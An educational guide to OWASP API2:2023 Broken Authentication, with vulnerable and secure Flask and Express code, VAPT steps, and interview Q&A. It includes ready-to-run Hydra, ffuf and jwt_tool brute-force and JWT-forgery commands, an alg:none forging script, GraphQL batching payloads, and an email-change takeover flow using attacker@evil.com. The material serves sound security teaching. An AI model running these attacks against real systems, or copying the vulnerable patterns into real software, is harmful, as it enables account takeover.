# 🔐 API2:2023 – Broken Authentication

> **OWASP API Security Top 10 – 2023 Edition**
> **Risk Rating:** 🔴 Critical | **Prevalence:** Common | **Exploitability:** Easy

---

## 📑 Table of Contents

1. [What is Broken Authentication?](#what-is-broken-authentication)
2. [Why is it #2?](#why-is-it-2)
3. [How Does It Work?](#how-does-it-work)
4. [Attack Flow Diagram](#attack-flow-diagram)
5. [Vulnerable vs Secure Code](#vulnerable-vs-secure-code)
6. [Real-World Attack Scenarios](#real-world-attack-scenarios)
7. [VAPT Testing Guide](#vapt-testing-guide)
8. [Tools & Techniques](#tools--techniques)
9. [Prevention & Mitigation](#prevention--mitigation)
10. [Interview Q&A](#interview-qa)
11. [Quick Reference Card](#quick-reference-card)
12. [References](#references)

---

## What is Broken Authentication?

**Broken Authentication** occurs when API authentication mechanisms are implemented incorrectly, allowing attackers to compromise authentication tokens or exploit implementation flaws to assume other users' identities temporarily or permanently.

### 💡 In Simple Terms

Think of authentication as the **"front door lock"** of your API. If the lock is:

- Made of cheap material (weak tokens)
- Has a key that never expires (no token expiry)
- Can be opened with any key (no validation)
- Allows unlimited attempts (no rate limiting)

...then anyone can walk right in.

### 🧩 Key Concepts

| Term                    | Meaning                                                    |
| ----------------------- | ---------------------------------------------------------- |
| **Authentication**      | Verifying **who** the user is (identity)                   |
| **Authorization**       | Verifying **what** the user can do (permissions)           |
| **JWT**                 | JSON Web Token – A self-contained token for authentication |
| **OAuth 2.0**           | A delegation protocol (NOT an authentication mechanism)    |
| **API Key**             | An identifier for API clients, NOT for user authentication |
| **Credential Stuffing** | Using leaked username/password pairs from other breaches   |
| **Brute Force**         | Systematically trying all possible passwords               |

### ⚠️ Authentication ≠ Authorization

```
Authentication: "Who are you?"     → Login, tokens, passwords
Authorization:  "What can you do?" → Permissions, roles, access control

API2 deals with AUTHENTICATION (proving identity)
API1/API5 deal with AUTHORIZATION (verifying permissions)
```

---

## Why is it #2?

1. **APIs are prime targets** – Authentication endpoints are always exposed and publicly accessible.
2. **Complex flows** – Modern authentication involves multiple flows (OAuth, SAML, JWT, API keys), increasing the attack surface.
3. **Microservices add complexity** – Each service may implement authentication differently, creating inconsistencies.
4. **Token-based auth misunderstood** – Developers often misconfigure JWT, accept unsigned tokens, or skip expiry checks.
5. **High impact** – Successful exploitation means complete account takeover.

---

## How Does It Work?

### 🎯 Common Authentication Weaknesses

```
┌────────────────────────────────────────────────────────┐
│              Authentication Weaknesses                  │
├────────────────────────────────────────────────────────┤
│                                                         │
│  1. 🔑 Weak Credentials                                │
│     └─ No password policy, default passwords            │
│                                                         │
│  2. 🔄 No Rate Limiting                                │
│     └─ Unlimited login attempts → brute force           │
│                                                         │
│  3. 📜 JWT Misconfigurations                            │
│     ├─ {"alg":"none"} accepted                          │
│     ├─ Weak signing keys                                │
│     ├─ No expiry validation                             │
│     └─ Unsigned tokens accepted                         │
│                                                         │
│  4. 🔗 Token in URL                                    │
│     └─ Auth tokens passed in query parameters           │
│                                                         │
│  5. 🚫 No Re-Authentication                            │
│     └─ Sensitive operations without password confirm     │
│                                                         │
│  6. 🏗️ Microservice Trust                              │
│     └─ Internal services accessed without auth          │
│                                                         │
│  7. 🔓 GraphQL Batching                                │
│     └─ Bypass rate limits via batch queries              │
│                                                         │
└────────────────────────────────────────────────────────┘
```

### 🧬 Types of Authentication Attacks on APIs

#### 1. **Credential Stuffing**

Using leaked credentials from data breaches against the API.

```http
POST /api/login
Content-Type: application/json

{"username": "user@email.com", "password": "leaked_password_123"}
```

#### 2. **Brute Force Attack**

Systematically trying passwords against a target account.

```http
POST /api/login  →  {"username": "victim", "password": "password1"}
POST /api/login  →  {"username": "victim", "password": "password2"}
POST /api/login  →  {"username": "victim", "password": "password3"}
... repeat thousands of times
```

#### 3. **JWT Algorithm Confusion**

Tricking the server into accepting tokens signed with a different algorithm.

```json
// Original token header
{"alg": "RS256", "typ": "JWT"}

// Attacker's manipulated header
{"alg": "none", "typ": "JWT"}     // No signature required!
// OR
{"alg": "HS256", "typ": "JWT"}     // Use public key as HMAC secret
```

#### 4. **GraphQL Batching Bypass**

Sending multiple login attempts in a single request to bypass per-request rate limiting.

```json
POST /graphql
[
    {"query": "mutation{login(username:\"victim\",password:\"pass1\"){token}}"},
    {"query": "mutation{login(username:\"victim\",password:\"pass2\"){token}}"},
    {"query": "mutation{login(username:\"victim\",password:\"pass3\"){token}}"},
    // ... 1000 attempts in ONE request
]
```

#### 5. **Account Takeover via Email Change**

Changing account email without re-authentication, then resetting password.

```http
PUT /api/account
Authorization: Bearer <stolen_token>

{"email": "attacker@evil.com"}
```

Then:

```http
POST /api/forgot_password
{"email": "attacker@evil.com"}  // Reset password sent to attacker
```

---

## Attack Flow Diagram

### Credential Stuffing Flow

```
┌─────────────┐    ┌──────────────┐    ┌─────────────────┐
│   Attacker   │    │   API Server  │    │  User Database   │
└──────┬──────┘    └──────┬───────┘    └────────┬────────┘
       │                   │                      │
       │ 1. POST /login    │                      │
       │ user1:pass1       │                      │
       │──────────────────►│ 2. Check credentials │
       │                   │─────────────────────►│
       │                   │ ◄── Invalid ─────────│
       │ ◄── 401 ─────────│                      │
       │                   │                      │
       │ 3. POST /login    │                      │
       │ user2:pass2       │                      │
       │──────────────────►│ 4. Check credentials │
       │  ⚠️ No rate limit │─────────────────────►│
       │                   │ ◄── Valid! ──────────│
       │ ◄── 200 + Token ─│                      │
       │                   │                      │
       │ 5. Access API     │                      │
       │ with stolen token │                      │
       │──────────────────►│                      │
       │ ◄── User Data ───│  🚨 ACCOUNT TAKEOVER │
```

### JWT None Algorithm Attack

```
┌─────────────────────────────────────────────────────────────┐
│                                                              │
│  LEGITIMATE JWT (RS256 signed):                             │
│  Header:  {"alg":"RS256","typ":"JWT"}                       │
│  Payload: {"user":"normal_user","role":"user","exp":...}    │
│  Signature: [Valid RS256 Signature]                          │
│                                                              │
│  ─────────────────────────────────────────────────────────── │
│                                                              │
│  FORGED JWT (No signature):                                 │
│  Header:  {"alg":"none","typ":"JWT"}     ← Changed!         │
│  Payload: {"user":"admin","role":"admin","exp":...}  ← Mod! │
│  Signature: [empty]                       ← Removed!        │
│                                                              │
│  If server accepts alg:none → Attacker is now admin 🚨      │
│                                                              │
└─────────────────────────────────────────────────────────────┘
```

---

## Vulnerable vs Secure Code

### ❌ Vulnerable: No Rate Limiting on Login

```python
# ❌ VULNERABLE – No brute force protection
@app.route('/api/login', methods=['POST'])
def login():
    data = request.get_json()
    user = User.query.filter_by(username=data['username']).first()

    if user and user.check_password(data['password']):
        token = create_access_token(identity=user.id)
        return jsonify({"token": token}), 200

    # ⚠️ No rate limiting, no account lockout, no delay
    return jsonify({"error": "Invalid credentials"}), 401
```

### ✅ Secure: Rate Limiting + Account Lockout

```python
from flask_limiter import Limiter

limiter = Limiter(app, key_func=get_remote_address)

# ✅ SECURE – Rate limited + account lockout
@app.route('/api/login', methods=['POST'])
@limiter.limit("5 per minute")  # ✅ Rate limit
def login():
    data = request.get_json()
    user = User.query.filter_by(username=data['username']).first()

    if not user:
        return jsonify({"error": "Invalid credentials"}), 401

    # ✅ Check if account is locked
    if user.is_locked():
        return jsonify({"error": "Account locked. Try again later."}), 429

    if user.check_password(data['password']):
        user.reset_failed_attempts()  # ✅ Reset on success
        token = create_access_token(
            identity=user.id,
            expires_delta=timedelta(hours=1)  # ✅ Token expiry
        )
        return jsonify({"token": token}), 200

    user.increment_failed_attempts()  # ✅ Track failures
    if user.failed_attempts >= 5:
        user.lock_account(duration=timedelta(minutes=30))  # ✅ Lockout

    return jsonify({"error": "Invalid credentials"}), 401
```

### ❌ Vulnerable: JWT Without Proper Validation

```javascript
// ❌ VULNERABLE – Doesn't verify algorithm or expiry properly
const jwt = require("jsonwebtoken");

app.use((req, res, next) => {
  const token = req.headers.authorization?.split(" ")[1];

  try {
    // ⚠️ No algorithm restriction – accepts "none", "HS256" with wrong key
    const decoded = jwt.decode(token); // decode ≠ verify!
    req.user = decoded;
    next();
  } catch (err) {
    res.status(401).json({ error: "Invalid token" });
  }
});
```

### ✅ Secure: Proper JWT Validation

```javascript
// ✅ SECURE – Strict algorithm enforcement + full verification
const jwt = require("jsonwebtoken");

const JWT_SECRET = process.env.JWT_SECRET; // Strong secret from env

app.use((req, res, next) => {
  const token = req.headers.authorization?.split(" ")[1];
  if (!token) return res.status(401).json({ error: "No token" });

  try {
    const decoded = jwt.verify(token, JWT_SECRET, {
      algorithms: ["HS256"], // ✅ Restrict to specific algorithm
      maxAge: "1h", // ✅ Enforce token expiry
      issuer: "your-api.com", // ✅ Validate issuer
      audience: "your-app", // ✅ Validate audience
    });
    req.user = decoded;
    next();
  } catch (err) {
    if (err.name === "TokenExpiredError") {
      return res.status(401).json({ error: "Token expired" });
    }
    return res.status(401).json({ error: "Invalid token" });
  }
});
```

### ❌ Vulnerable: Sensitive Action Without Re-Auth

```python
# ❌ VULNERABLE – Email change without password confirmation
@app.route('/api/account', methods=['PUT'])
@jwt_required()
def update_account():
    data = request.get_json()
    user = User.query.get(get_jwt_identity())

    # ⚠️ Attacker with stolen token can change email → account takeover
    user.email = data.get('email', user.email)
    db.session.commit()
    return jsonify({"message": "Account updated"}), 200
```

### ✅ Secure: Re-Authentication for Sensitive Operations

```python
# ✅ SECURE – Requires current password for sensitive changes
@app.route('/api/account', methods=['PUT'])
@jwt_required()
def update_account():
    data = request.get_json()
    user = User.query.get(get_jwt_identity())

    # ✅ Require password confirmation for sensitive operations
    if 'email' in data or 'password' in data:
        current_password = data.get('current_password')
        if not current_password or not user.check_password(current_password):
            return jsonify({"error": "Current password required"}), 403

    if 'email' in data:
        user.email = data['email']
        send_email_verification(user.email)  # ✅ Verify new email

    db.session.commit()
    return jsonify({"message": "Account updated"}), 200
```

---

## Real-World Attack Scenarios

### 📌 Scenario 1: GraphQL Batching Bypass

**Setup:** An API uses GraphQL with per-request rate limiting (3 requests/minute).

**Normal Login:**

```graphql
POST /graphql
{
    "query": "mutation { login(username:\"victim\", password:\"test123\") { token } }"
}
```

**Attack – Batch 1000 login attempts in ONE request:**

```json
POST /graphql
[
    {"query": "mutation{login(username:\"victim\",password:\"password\"){token}}"},
    {"query": "mutation{login(username:\"victim\",password:\"123456\"){token}}"},
    {"query": "mutation{login(username:\"victim\",password:\"qwerty\"){token}}"},
    {"query": "mutation{login(username:\"victim\",password:\"admin\"){token}}"},
    {"query": "mutation{login(username:\"victim\",password:\"letmein\"){token}}"}
]
```

**Impact:** 1000 password attempts counted as 1 request → bypasses rate limiting entirely.

---

### 📌 Scenario 2: Account Takeover via Missing Re-Auth

**Setup:** API allows email change without password confirmation.

**Step 1:** Attacker steals or intercepts a JWT token (via XSS, logs, etc.)

**Step 2:** Change victim's email:

```http
PUT /account
Authorization: Bearer <stolen_token>

{"email": "attacker@evil.com"}
```

**Step 3:** Trigger password reset:

```http
POST /forgot_password
{"email": "attacker@evil.com"}
```

**Step 4:** Reset link goes to attacker → Full account takeover.

---

### 📌 Scenario 3: JWT Algorithm Manipulation

**Attack Steps:**

```python
import jwt
import base64

# Step 1: Decode the original token (without verification)
original_token = "eyJhbGciOiJSUzI1NiJ9.eyJ1c2VyIjoibm9ybWFsIiwicm9sZSI6InVzZXIifQ.signature"

# Step 2: Create a forged token with alg:none
forged_payload = {
    "user": "admin",
    "role": "admin",
    "exp": 9999999999
}

# Step 3: Create token without signature
forged_token = jwt.encode(forged_payload, None, algorithm="none")

# Step 4: Use forged token
# GET /api/admin/dashboard
# Authorization: Bearer <forged_token>
```

---

## VAPT Testing Guide

### 🔍 Step-by-Step Testing Process

#### Step 1: Identify Authentication Endpoints

```
POST /api/login
POST /api/register
POST /api/forgot_password
POST /api/reset_password
POST /api/token/refresh
POST /api/verify_otp
PUT  /api/account (email, password changes)
```

#### Step 2: Test Credential Attacks

| Test                   | Method                      | Expected                      |
| ---------------------- | --------------------------- | ----------------------------- |
| Brute force            | Try 100+ passwords          | Should be rate limited/locked |
| Credential stuffing    | Use leaked credentials list | Should be blocked             |
| Default credentials    | Try admin:admin, test:test  | Should fail                   |
| Empty password         | Send empty/null password    | Should fail                   |
| SQL injection in login | `' OR 1=1 --`               | Should fail                   |

#### Step 3: Test Token Security

```bash
# Decode JWT without verification
echo "YOUR_JWT_TOKEN" | cut -d'.' -f2 | base64 -d 2>/dev/null

# Check if alg:none is accepted
# Modify header to {"alg":"none"} and remove signature

# Check token expiry
# Use expired token → Should return 401

# Check if token is in URL
# Look for ?token= or ?api_key= in URLs

# Test token without signature
# Remove the signature part of JWT → Should return 401
```

#### Step 4: Test Password Policy

```json
// Try weak passwords
{"username": "test", "password": "123"}        // Too short
{"username": "test", "password": "password"}   // Common password
{"username": "test", "password": "aaaaaaaa"}   // No complexity
```

#### Step 5: Test Re-Authentication

```http
# Try changing email without current password
PUT /api/account
Authorization: Bearer <token>
{"email": "newemail@test.com"}

# Try changing password without current password
PUT /api/account
Authorization: Bearer <token>
{"password": "new_password"}

# Expected: 403 – Current password required
```

### 📋 Authentication Testing Checklist

| #   | Test Case                                     | Status |
| --- | --------------------------------------------- | ------ |
| 1   | Rate limiting on login endpoint?              | ☐      |
| 2   | Account lockout after N failures?             | ☐      |
| 3   | JWT algorithm validated?                      | ☐      |
| 4   | JWT expiry enforced?                          | ☐      |
| 5   | JWT signature verified (not just decoded)?    | ☐      |
| 6   | Tokens not in URL?                            | ☐      |
| 7   | Re-auth for sensitive operations?             | ☐      |
| 8   | Strong password policy enforced?              | ☐      |
| 9   | GraphQL batching doesn't bypass rate limits?  | ☐      |
| 10  | Forgot password flow rate limited?            | ☐      |
| 11  | API keys not used for user auth?              | ☐      |
| 12  | OAuth implementation correct?                 | ☐      |
| 13  | MFA available and enforced for sensitive ops? | ☐      |
| 14  | Tokens invalidated on logout?                 | ☐      |

---

## Tools & Techniques

### 🛠️ Hydra (Brute Force)

```bash
# Brute force API login
hydra -l victim@email.com -P /usr/share/wordlists/rockyou.txt \
    target.com https-post-form \
    "/api/login:username=^USER^&password=^PASS^:Invalid credentials"
```

### 🛠️ Burp Suite

1. **Intruder** – Automate brute force attacks on login endpoints.
2. **JWT Editor Extension** – Manipulate JWT tokens (algorithm, payload).
3. **Sequencer** – Analyze token randomness.

### 🛠️ jwt_tool

```bash
# Install
pip install jwt_tool

# Decode a token
python3 jwt_tool.py <token>

# Test for alg:none
python3 jwt_tool.py <token> -X a

# Test for key confusion (RS256 → HS256)
python3 jwt_tool.py <token> -X k -pk public_key.pem

# Brute force JWT secret
python3 jwt_tool.py <token> -C -d /path/to/wordlist.txt
```

### 🛠️ ffuf (Fuzzing)

```bash
# Fuzz login endpoint
ffuf -u https://target.com/api/login -X POST \
    -H "Content-Type: application/json" \
    -d '{"username":"victim","password":"FUZZ"}' \
    -w /usr/share/wordlists/rockyou.txt \
    -fr "Invalid credentials"
```

### 🛠️ Python Script for Token Analysis

```python
import jwt
import json
import base64

def analyze_jwt(token):
    """Analyze JWT token for common vulnerabilities."""
    parts = token.split('.')

    # Decode header
    header = json.loads(
        base64.urlsafe_b64decode(parts[0] + '==')
    )
    print(f"Algorithm: {header.get('alg')}")
    print(f"Type: {header.get('typ')}")

    # Decode payload
    payload = json.loads(
        base64.urlsafe_b64decode(parts[1] + '==')
    )
    print(f"Payload: {json.dumps(payload, indent=2)}")

    # Check for vulnerabilities
    if header.get('alg') == 'none':
        print("⚠️  VULNERABLE: Algorithm is 'none'!")

    if 'exp' not in payload:
        print("⚠️  VULNERABLE: No expiry set!")

    if header.get('alg', '').startswith('HS') and len(parts[2]) < 20:
        print("⚠️  SUSPICIOUS: Short signature, possible weak key")

    return header, payload

# Usage
analyze_jwt("eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiYWRtaW4ifQ.signature")
```

---

## Prevention & Mitigation

### ✅ Comprehensive Prevention Strategy

| #   | Strategy                     | Details                                                          |
| --- | ---------------------------- | ---------------------------------------------------------------- |
| 1   | **Know all auth flows**      | Map mobile, web, SSO, deep links                                 |
| 2   | **Don't reinvent the wheel** | Use standard libraries for auth, JWT, password hashing           |
| 3   | **Rate limiting**            | Implement per-user, per-IP, and per-endpoint rate limits         |
| 4   | **Account lockout**          | Lock after N failed attempts with increasing delays              |
| 5   | **Strong JWT config**        | Enforce specific algorithms, validate expiry, verify signatures  |
| 6   | **Re-authentication**        | Require password for email changes, 2FA changes, password resets |
| 7   | **MFA**                      | Implement multi-factor authentication where possible             |
| 8   | **Password policy**          | Minimum length, complexity, check against breached passwords     |
| 9   | **API keys ≠ user auth**     | API keys are for client auth, not user identity                  |
| 10  | **GraphQL batching limits**  | Limit operations per batch request                               |

### 🏗️ Secure JWT Implementation

```python
import jwt
from datetime import datetime, timedelta
import os

class JWTManager:
    """Secure JWT implementation with all best practices."""

    def __init__(self):
        self.secret = os.environ['JWT_SECRET']  # ✅ From environment
        self.algorithm = 'HS256'                 # ✅ Explicit algorithm
        self.expiry = timedelta(hours=1)         # ✅ Short expiry
        self.issuer = 'your-api.com'             # ✅ Issuer claim
        self.audience = 'your-app'               # ✅ Audience claim

    def create_token(self, user_id, role):
        payload = {
            'sub': user_id,
            'role': role,
            'iat': datetime.utcnow(),
            'exp': datetime.utcnow() + self.expiry,  # ✅ Expiry
            'iss': self.issuer,                        # ✅ Issuer
            'aud': self.audience,                      # ✅ Audience
            'jti': str(uuid.uuid4()),                  # ✅ Unique token ID
        }
        return jwt.encode(payload, self.secret, algorithm=self.algorithm)

    def verify_token(self, token):
        try:
            decoded = jwt.decode(
                token,
                self.secret,
                algorithms=[self.algorithm],        # ✅ Restrict algorithms
                issuer=self.issuer,                 # ✅ Validate issuer
                audience=self.audience,             # ✅ Validate audience
                options={
                    'require': ['exp', 'iat', 'sub', 'iss'],  # ✅ Required claims
                    'verify_exp': True,             # ✅ Verify expiry
                }
            )

            # ✅ Optional: Check if token is blacklisted (for logout)
            if self.is_blacklisted(decoded.get('jti')):
                raise jwt.InvalidTokenError('Token revoked')

            return decoded
        except jwt.ExpiredSignatureError:
            raise AuthError('Token expired')
        except jwt.InvalidTokenError as e:
            raise AuthError(f'Invalid token: {str(e)}')
```

---

## Interview Q&A

### ❓ Q1: What makes API authentication different from web authentication?

**A:** APIs typically use **token-based** authentication (JWT, OAuth tokens) instead of session cookies. This means: (1) Tokens are included in every request header, making them vulnerable to interception. (2) APIs often have multiple authentication flows (mobile, web, B2B). (3) No built-in browser protections (CSRF tokens, SameSite cookies). (4) Microservices may need to validate tokens independently.

---

### ❓ Q2: What is the JWT `alg:none` vulnerability?

**A:** Some JWT libraries accept `{"alg":"none"}` in the token header, which means **no signature is required**. An attacker can forge a token with any claims (e.g., `role: admin`) and set the algorithm to `none`, and the server accepts it without verification. Prevention: Always enforce a specific algorithm in your verification code and never accept `none`.

---

### ❓ Q3: How can GraphQL be exploited to bypass rate limiting?

**A:** GraphQL supports **query batching** – sending multiple queries in a single HTTP request. If rate limiting is applied **per HTTP request** (not per operation), an attacker can send 1000 login attempts as 1000 mutations in a single batch request, counting as only 1 request against the rate limiter. Fix: Rate limit per **operation**, not per request.

---

### ❓ Q4: What's the difference between `jwt.decode()` and `jwt.verify()`?

**A:** `jwt.decode()` simply decodes the token **without verifying the signature**. This is useful for reading claims but is **NOT security**. `jwt.verify()` decodes AND verifies the signature, expiry, and other claims. Always use `verify()` for authentication. Using `decode()` instead of `verify()` is a critical vulnerability.

---

### ❓ Q5: Why shouldn't API keys be used for user authentication?

**A:** API keys identify the **application/client**, not the **user**. They're typically: (1) Long-lived and rarely rotated. (2) Shared across multiple users of the same app. (3) Passed in URLs or headers without encryption context. (4) Not tied to a specific user session. Use API keys for **client identification** and OAuth/JWT for **user authentication**.

---

### ❓ Q6: How would you test for broken authentication in a VAPT?

**A:**

1. **Brute force** – Test rate limiting on login/forgot-password endpoints.
2. **JWT analysis** – Decode tokens, test `alg:none`, check for expired token acceptance.
3. **Token exposure** – Check if tokens appear in URLs, logs, or responses.
4. **Re-authentication** – Test if sensitive operations require password confirmation.
5. **Password policy** – Try weak passwords during registration.
6. **GraphQL batching** – Send batch login mutations to bypass rate limits.
7. **Token invalidation** – Check if tokens are invalidated after logout/password change.

---

### ❓ Q7: What is credential stuffing and how is it different from brute force?

**A:**

- **Brute Force**: Systematically trying ALL possible password combinations against one account. Slow but doesn't need leaked data.
- **Credential Stuffing**: Using **previously leaked** username/password pairs from other data breaches. Much faster because it uses real credentials that users likely reuse. Defense: Rate limiting + MFA + breached password detection (e.g., HaveIBeenPwned API).

---

## Quick Reference Card

```
╔══════════════════════════════════════════════════════════╗
║        API2:2023 – Broken Authentication                 ║
╠══════════════════════════════════════════════════════════╣
║                                                          ║
║  WHAT:  Weak/missing authentication mechanisms           ║
║  WHERE: Login, tokens, password reset, account changes   ║
║  HOW:   Brute force, JWT tampering, GraphQL batching     ║
║  RISK:  Complete account takeover                        ║
║                                                          ║
║  TEST:  Brute force, JWT analysis, token exposure        ║
║  TOOL:  Hydra, jwt_tool, Burp Suite, ffuf               ║
║                                                          ║
║  FIX:   ✅ Rate limit all auth endpoints                 ║
║         ✅ Enforce JWT algorithm & expiry                 ║
║         ✅ Require re-auth for sensitive ops              ║
║         ✅ Implement MFA                                  ║
║         ✅ Use jwt.verify(), NOT jwt.decode()             ║
║         ✅ Don't use API keys for user auth               ║
║                                                          ║
║  CVSS:  High (7.0+)                                     ║
║  CWE:   CWE-287, CWE-307, CWE-798                      ║
╚══════════════════════════════════════════════════════════╝
```

---

## References

| Resource                         | Link                                                                           |
| -------------------------------- | ------------------------------------------------------------------------------ |
| OWASP API2:2023                  | https://owasp.org/API-Security/editions/2023/en/0xa2-broken-authentication/    |
| OWASP Authentication Cheat Sheet | https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html |
| CWE-287: Improper Authentication | https://cwe.mitre.org/data/definitions/287.html                                |
| CWE-307: Brute Force             | https://cwe.mitre.org/data/definitions/307.html                                |
| JWT Best Practices (RFC 8725)    | https://tools.ietf.org/html/rfc8725                                            |
| jwt_tool                         | https://github.com/ticarpi/jwt_tool                                            |
| HaveIBeenPwned API               | https://haveibeenpwned.com/API/v3                                              |

---

> 📝 **Author's Note:** Authentication is the **gateway** to your entire API. A single weakness here can compromise every user account. Always use battle-tested libraries, never roll your own crypto, and remember: OAuth is NOT authentication – it's delegation!
